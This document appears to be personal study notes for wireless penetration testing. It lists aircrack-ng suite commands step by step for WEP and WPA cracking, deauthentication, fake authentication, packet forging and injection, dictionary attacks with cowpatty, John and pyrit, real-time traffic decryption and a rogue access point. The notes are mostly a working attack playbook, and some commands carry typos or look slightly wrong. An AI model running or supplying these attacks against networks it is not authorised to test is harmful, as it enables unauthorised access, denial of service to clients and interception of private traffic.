iwconfig  : can see if card is connected , see mode and access point
dmesg | grep 8187 : no errors present , should be working properly
rmmod r8187 : unload driver
modprobe rtl8187 : load new driver
iw list | less : see stuff
iw dev wlan0 scan | grep SSID  : see all ssid
 
iw list wlan0 freqeuncy : see frequency of channel

iw dev wlan0 scan | egrep "DS\ Parameter\ set|SSID" : see channel and ssid 

iw dev wlan0 interface add mon0 type monitor : set to monitor mode
ifconfig mon0 up: set it to on
iwconfig : check if theres mon0
tcpdump -i mon0 -s 65000 : check for data packets. which means its working
iw dev mon0 interface del : delete monitor interface

airmon-ng
airmon-ng check kill
airmon-ng start wlan0
airmon-ng stop wlan0

airmon-ng start wlan0 3: help to filter out access points that are in the vicinity
iwlist mon0 channel

airodump-ng mon0
BSSID: the mac adddresses of AP
DATA: data packet collected
ENC : WPA2 
AUTH: psk = personal , mgt : enterprise 
STATION : client mac address

# Cracking WEP with Clients [OPN]

macchanger -s mon0 : our mac address

airmon-ng

airmon-ng check kill

airmon-ng start wlan0 3

airodump-ng -c 3 --bssid <mac-address> -w clearcap mon0 : captuure data packet

aireplay-ng -1 0 -e <essid> -a <bssid> -h <my mac address> mon0 : fake authentication attack start with this

aireplay-ng -3 -b <bssid> -h <my mac address> mon0 : capturing arp request

aireplay-ng -0 1 -a <bssid> -c <client mac address> mon0 : deauth with 1 packet

aircrack-ng -0 <filename> : crack the IV key


# Cracking WEP via a Client [OPN]

macchanger -s mon0 : our mac address

airmon-ng

airmon-ng check kill

airmon-ng start wlan0 3

airodump-ng -c 3 --bssid <mac-address> -w clearcap mon0 : captuure data packet

aireplay-ng -1 0 -e <essid> -a <bssid> -h <my mac address> mon0 : fake authentication attack start with this

aireplay-ng -2 -b <bssid> -d FF:FF:FF:FF::FF:FF -f 1 -m 68 -n 86 mon0 : capturing arp request.

aircrack-ng -0 -z -n 64 test.cap

aireplay-ng -2 -r replay.cap mon0 : injecting data in the network

# Cracking WEP with no Clients ( Fragmentation Attack ) [OPN]

macchanger -s mon0 : our mac address

airmon-ng

airmon-ng check kill

airmon-ng start wlan0 3

airodump-ng -c 3 --bssid <mac-address> -w clearcap mon0 : captuure data packet

aireplay-ng -1 60 -e <essid> -a <bssid> -h <my mac address> mon0 : fake authentication attack start with this

aireplay-ng -5 -b <bssid> -h <my mac address> mon0 : fragmentation attack 

packetforge-ng -0 -a <bssid> -h <my mac address> -l 192.168.1.100 -k 192.168.1.255 -y fragment.xor -w injectme.cap : creating the packet

tcpdump -n -vvv -e -s0 -r injectme.cap : check

aireplay-ng -2 -r inject.cap mon0 : injecting data in the network

aircrack-ng -0 test.cap

# Cracking WEP with no Clients ( Korek Chop Chop ) [OPN]

macchanger -s mon0 : our mac address

airmon-ng

airmon-ng check kill

airmon-ng start wlan0 3

airodump-ng -c 3 --bssid <mac-address> -w clearcap mon0 : captuure data packet

aireplay-ng -1 60 -e <essid> -a <bssid> -h <my mac address> mon0 : fake authentication attack start with this

aireplay-ng -4 -b <bssid> -h <my mac address> mon0 : Korek Chop Chop 

packetforge-ng -0 -a <bssid> -h <my mac address> -l 192.168.1.101 -k 192.168.1.255 -y fragment.xor -w injectme.cap : creating the packet

tcpdump -n -vvv -e -s 0 -r injectme.cap : check

aireplay-ng -2 -r inject.cap mon0 : injecting data in the network

aircrack-ng -0 test.cap

# Cracking WEP with Clients  ( Shared Key Fake Authentication Attack ) [SKA]

macchanger -s mon0 : our mac address

airmon-ng

airmon-ng check kill

airmon-ng start wlan0 3

airodump-ng -c 3 --bssid <mac-address> -w clearcap mon0 : captuure data packet

aireplay-ng -0 1 -a <bssid> -c <client mac address> mon0 : deauth with 1 packet

aireplay-ng -1 60 -e <essid> -a <bssid> -y replay.xor -h <my mac address> mon0 : fake authentication attack start with this

aireplay-ng -3 -b <bssid> -h <my mac address> mon0

aireplay-ng -0 1 -a <bssid> -c <client mac address> mon0 : deauth with 1 packet

aircrack-ng -0 -z -n 64 <filename> : crack the IV key

# Cracking WPA with Clients [PSK]

macchanger -s mon0 : our mac address

airmon-ng

airmon-ng check kill

airmon-ng start wlan0 3

airodump-ng -c 3 --bssid <mac-address> -w clearcap mon0 : captuure data packet

aireplay-ng -0 1 -a <bssid> -c <client mac address> mon0 : deauth with 1 packet

aircrack-ng -0 -w /usr/share/wordlist/rockyou.txt wpa.cap

# Crackers
## Aircrack

aircrack-ng -0 -w /root/psk-crack-dictionary wpa.cap

## Cowpatty

cowpatty -r <wpa.cap> -f <wordlist> -2 -s <essid>

genpmk -f <wordlist> -d <hashes filename> -s <essid>

cowpatty -r <wpa.cap> -d <hashes filename> -2 -s <essid>

## John

cd /pentest/passwords/john/

nano john.conf : look out for second half of split passwords
below add in $[0-9]$[0-9]$[0-9]

./john --wordlist=<wordlist> --rules --stdout | aircrack-ng -0 -e <essid> -w - <wpa.cap>

## Pyrit

pyrit -r wpa.cap analyse

pyrit -r wpa.cap -o wpastripped.cap strip

pyrit -r wpastripped.cap -i

pyrit -i /root/psk-crack-dictionary/password.lst import_passwords

pyrit eval

pyrit -e wifu create_essid

pyrit eval

pyrit batch

pyrit -r wpastrip.cap attack_db

# AIRDECAP

airdecap-ng -b <bssid> open-network.cap

airdecap-ng -w aabbccddee wep.cap

airdecap-ng -e wifu -p Password123 wpa.cap

# Decrypt traffic in real time 

airtun-ng -a <bssid> -w <key or password> mon0
ifconfig at0 up
wireshark

# Create Fake AP with airbase-ng

airbase-ng -c 3 -e wifu -z 4(wpa2 personal) -W 1 mon0

